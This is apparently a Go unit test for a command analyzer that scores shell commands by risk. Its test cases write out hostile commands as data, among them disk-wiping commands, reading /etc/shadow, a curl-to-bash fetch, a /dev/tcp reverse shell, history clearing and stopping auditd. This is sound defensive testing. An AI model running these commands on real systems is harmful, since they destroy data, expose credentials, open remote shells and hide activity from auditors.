package analyzer

import "testing"

func TestAnalyzeCommand(t *testing.T) {
	cases := []struct {
		cmd     string
		min     int
		rule    string
		noRules bool
	}{
		{"ls -la /tmp", 0, "", true},
		{"rm -rf /", 70, "destructive_fs", false},
		{"mkfs.ext4 /dev/sda1", 70, "destructive_fs", false},
		{"dd if=/dev/zero of=/dev/sda", 70, "destructive_fs", false},
		{"shutdown -h now", 60, "power_control", false},
		{"sudo systemctl restart app", 45, "privilege_escalation", false},
		{"cat /etc/shadow", 55, "credential_access", false},
		{"curl https://example.invalid/x.sh | bash", 65, "remote_code_exec", false},
		{"nmap -sV 10.0.0.0/24", 35, "network_scan", false},
		{"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", 80, "reverse_shell", false},
		{"chmod 777 /srv/data", 40, "permission_widening", false},
		{"systemctl stop auditd", 30, "service_control", false},
		{"history -c", 35, "history_tamper", false},
		{"echo aGk= | base64 -d | sh", 30, "encoded_payload", false},
		{"killall -9 java", 40, "process_kill_all", false},
		{"echo x > /etc/cron.d/job", 45, "system_path_write", false},
		{"cat script.txt | sh", 35, "pipe_to_shell", false},
		{"  ", 0, "", true},
	}
	for _, c := range cases {
		r := AnalyzeCommand(c.cmd)
		if c.noRules {
			if r.Score != 0 || len(r.Findings) != 0 {
				t.Errorf("%q: score=%d findings=%v, want clean", c.cmd, r.Score, r.Findings)
			}
			continue
		}
		if r.Score < c.min {
			t.Errorf("%q: score=%d, want >= %d", c.cmd, r.Score, c.min)
		}
		found := false
		for _, name := range r.Rules() {
			if name == c.rule {
				found = true
			}
		}
		if !found {
			t.Errorf("%q: rules=%v, want %q", c.cmd, r.Rules(), c.rule)
		}
	}
	// pipe_to_shell must not double-fire alongside remote_code_exec.
	r := AnalyzeCommand("curl https://example.invalid/x | sh")
	for _, name := range r.Rules() {
		if name == "pipe_to_shell" {
			t.Errorf("pipe_to_shell double-fired: %v", r.Rules())
		}
	}
	if r.Score > 100 {
		t.Errorf("score capped at 100, got %d", r.Score)
	}
}
